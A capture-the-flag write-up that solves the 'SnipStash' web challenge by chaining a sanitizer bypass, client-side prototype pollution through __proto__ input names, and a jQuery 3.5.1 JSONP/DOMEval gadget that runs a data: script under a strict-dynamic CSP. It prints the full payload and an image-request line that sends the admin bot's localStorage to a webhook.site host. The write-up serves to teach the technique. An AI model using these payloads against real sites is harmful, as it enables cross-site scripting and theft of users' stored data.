# SnipStash - Prototype Pollution to jQuery 3.5.1 DOMEval gadget, beginner level

[Overview](README.md) | [Solution](solve.md) | [Русский](solve.ru.md) | [Challenge](https://backdoor.infoseciitr.in/challenges#SnipStash-34) | [Tournament](../../README.md)

## What the task was

SnipStash is a small page for sharing HTML snippets. You type a snippet into a textarea, press
"Update preview", and the page reloads with your snippet in the `note` query parameter:

    http://<host>:6017/?note=<your html>

The snippet is rendered inside `<div id="preview">`. There is also a "Share with the admin"
form: it sends the current URL to `POST /report` and an admin bot opens the link in a browser.
The flag is something the bot keeps in its browser storage.

So the goal is clear from the first minute: make our `note` HTML run JavaScript in the bot's
browser, and send the flag back to us.

## Step 1. The sanitizer

First, plain HTML and tags:

    <b>hi</b>                 -> stays as is
    <img src=x onerror=...>   -> <img src=x data-x=...>   (on* renamed)
    <a href="javascript:..."> -> <a href='blocked:...'>   (URL scheme blocked)

So the server has a sanitizer: event handlers are renamed to `data-x`, `javascript:` and
`data:` URL schemes are replaced with `blocked:`. Plain `<script>` is escaped to
`&lt;script>`.

But the sanitizer did not understand slash separators in tags:

    <img/src="x"/onerror=alert(1)>     -> unchanged
    <svg/onload=alert(1)>              -> unchanged

The browser parses `<img/src="x"/onerror=...>` as `<img src="x" onerror="...">`. We tried
that - and hit the second wall.

## Step 2. CSP

The page comes with this header:

    Content-Security-Policy: default-src 'none'; script-src 'nonce-...' 'strict-dynamic';
        style-src 'unsafe-inline'; img-src *; connect-src 'self'; base-uri 'none'

In plain words:

- `script-src 'nonce-...' 'strict-dynamic'` - only scripts that carry the page's random
  `nonce` attribute may run. The two real scripts (`/assets/app.bundle.js` and
  `/assets/report.js`) have it. Everything else - inline `onerror`, `javascript:` URLs,
  `<iframe srcdoc>`, `<object>`, `<embed>` - is blocked.
- `img-src *` - images may be loaded from any host. That is the exfiltration channel.
- `connect-src 'self'` - fetch and XHR only to the same site.

We checked all the usual XSS vectors (`onerror`, `javascript:`, `srcdoc`, `<object>`,
`<embed>`, `<meta refresh>`): the browser refused them with a CSP message. The slash trick
gets through the sanitizer but CSP kills the execution.

So the question changed: how to run a script that CSP considers trusted?

## Step 3. Reading the bundle

We downloaded `/assets/app.bundle.js` (654 KB) and `/assets/report.js`. The bundle is
obfuscated, but inside there is jQuery 3.5.1 and, at the end of the file, a small piece of
the application code itself.

There were two important things in that code.

### Reading `input[name]` from the preview

The application scans all `<input name=...>` elements on the page and for every element
builds a path from its name and writes the value there. Simplified:

    function setPath(obj, name, value) {
      let parts = name.replace(/\]/g, '').split('[');
      let cur = obj;
      for (let i = 0; i < parts.length - 1; i++) {
        let key = parts[i];
        if (cur[key] == null || typeof cur[key] !== 'object') cur[key] = {};
        cur = cur[key];
      }
      cur[parts[parts.length - 1]] = value;
    }

If the input name starts with `__proto__`, then `cur['__proto__']` is the global
`Object.prototype` - the object every JS object inherits from. Writing there changes
properties of all objects. That is **client-side prototype pollution**.

Example:

    <input name="__proto__[widgets]" value="1">

Now every object has `widgets = "1"`.

### The widgets branch

The same bundle has a function that runs on page load and looks like this (paraphrased):

    let widgets = cfg.widgets;          // no own property - inherited from Object.prototype
    if (widgets && widgets.enabled) {
      $('#widgets').attr(widgets);
      $.ajax({ url: '/widgets.json', dataType: 'json' }).done(function (manifest) {
        // loads /assets/widget.chunk.js and calls render(...)
      });
    }

With `Object.prototype.widgets = "1"` and `Object.prototype.enabled = "1"` the branch turns
on: the page sends the AJAX request and loads the chunk. That alone is not XSS yet.

## Step 4. Turning prototype pollution into code execution

Prototype pollution is there; the missing piece is a **gadget** - a place in a library that
uses an inherited property in a dangerous way. The version of jQuery is known: 3.5.1.

### Gadget idea 1: `data=x=?`

jQuery has JSONP support: if request parameters contain `=?`, jQuery treats the request as
JSONP and switches the response handling to **script** mode.

The application calls `$.ajax` with `url: '/widgets.json'` and `dataType: 'json'`. It has no
own `data` property - so an inherited `Object.prototype.data = "x=?"` is picked up as if it
were passed explicitly.

What happens:

1. jQuery sees `x=?` in `data`, JSONP logic kicks in;
2. the request becomes `/widgets.json?x=jQuery...`;
3. the server response (`{"v":1,"widgets":[]}`) is evaluated as a script via
   `jQuery.globalEval` -> `DOMEval`;
4. `DOMEval` creates a `<script>` with the response text and appends it to `<head>`.

Normally this only gives `Unexpected token ':'` - JSON is not valid JS. But the response text
is not what we want to run.

### Gadget idea 2: `src` in `DOMEval`

Look at `DOMEval` in jQuery 3.5.1:

    var preservedScriptAttributes = { type: true, src: true, nonce: true, noModule: true };

    function DOMEval(code, node, doc) {
      var script = doc.createElement("script");
      script.text = code;
      if (node) {
        for (i in preservedScriptAttributes) {
          val = node[i] || node.getAttribute && node.getAttribute(i);
          if (val) script.setAttribute(i, val);
        }
      }
      doc.head.appendChild(script);
    }

The loop walks the keys `type`, `src`, `nonce`, `noModule` and takes `val = node[i]`. `node`
is a plain object without its own `src`. So `node['src']` comes **from the prototype** -
where we put it:

    Object.prototype.src = "data:text/javascript,...our code..."

jQuery then calls `script.setAttribute('src', 'data:text/javascript,...')` on the created
script. When the script is appended to the DOM, the browser loads and executes it. The
`script.text = code` is ignored once `src` is set.

### Why CSP does not stop it

The policy has `'strict-dynamic'`: a script created and inserted by an already trusted script
(one with the nonce) is allowed to load anything. jQuery lives inside `app.bundle.js`, the
trusted script. Therefore `<script src="data:...">` created by jQuery is treated as trusted
and runs.

Final payload - four inputs in the preview:

    <input name="__proto__[widgets]" value="1">
    <input name="__proto__[enabled]" value="1">
    <input name="__proto__[data]"    value="x=?">
    <input name="__proto__[src]"     value="data:text/javascript,...our JS...">

## Step 5. Local check

We opened the URL with the payload in a local Chrome (Playwright) and checked that
`window.__pwn = 1` really appeared - the code from `data:text/javascript,...` executed.
Then it was time for the bot.

## Step 6. Sending it to the bot and collecting the data

`POST /report` with `{"url": "<our URL>"}`. A few seconds later a request from the bot's
browser arrived at our webhook (webhook.site).

### First try: `document.cookie`

We tried `document.cookie` first - it came back empty. The flag is not in a cookie (or the
cookie is `HttpOnly`).

### Second try: dump everything

We sent a payload that collects:

- `document.cookie`;
- `localStorage`;
- `sessionStorage`;
- `window.name` and `location.href`;
- `fetch` results for a few internal paths (`/flag`, `/admin`, `/api/flag`, `/widgets.json`,
  `/`, `/report`).

and sends it to the webhook with:

    new Image().src = 'https://webhook.site/...?d=' + encodeURIComponent(JSON.stringify(o));

`img-src *` allows the image request to any host, so the data leaves in the URL.

The bot's answer contained a JSON dump where `localStorage` had:

    {"flag": "flag{...}"}

(The keys `widgets`, `enabled`, `data`, `src` in the dump are not real localStorage entries -
they are inherited from the polluted `Object.prototype` and appear during the `for...in`
loop.)

## Step 7. The flag

Masked: `flag{...}` - the exact string is not stored in this repository.

## One-paragraph version (for interviews)

SnipStash renders a user-supplied `?note=` snippet through a sanitizer and serves it with
CSP `script-src 'nonce-...' 'strict-dynamic'`. The bundle reads `<input name="__proto__[x]">`
in the preview and writes values along that path, which gives client-side prototype pollution.
The widgets branch calls `$.ajax({url:'/widgets.json'})`; inherited `data="x=?"` switches
jQuery 3.5.1 into JSONP/script mode, and `DOMEval` reads the inherited `Object.prototype.src`,
so a `data:text/javascript` script is created by trusted code and runs under
`'strict-dynamic'`. The script sends `localStorage` through an `<img>` (`img-src *` allows any
host). The flag was in `localStorage` of the admin bot.

## What did not work and why

- Plain `<script>`, `onerror`, `javascript:` - blocked by the sanitizer and by CSP.
- Slash-separated tags (`<img/src/onerror=...>`, `<svg/onload=...>`) - passed the sanitizer,
  but inline execution is blocked by CSP (no nonce).
- `<iframe srcdoc>`, `<object data=data:...>`, `<embed>`, `<meta refresh>` to `javascript:` -
  CSP `default-src 'none'` / `script-src` blocked them.
- JSONP via `jsonp` + `jsonpCallback` - jQuery needs a `=` placeholder in `data`/`url`, and the
  endpoint returns plain JSON; only a syntax error comes out.
- `document.cookie` - empty (flag is in `localStorage`, not cookies).
- `$.get`-style gadgets (e.g. `__proto__[url]` overriding the URL) - the app calls `$.ajax`
  with an explicit object; `url` and `dataType` are own properties and are not overridden.
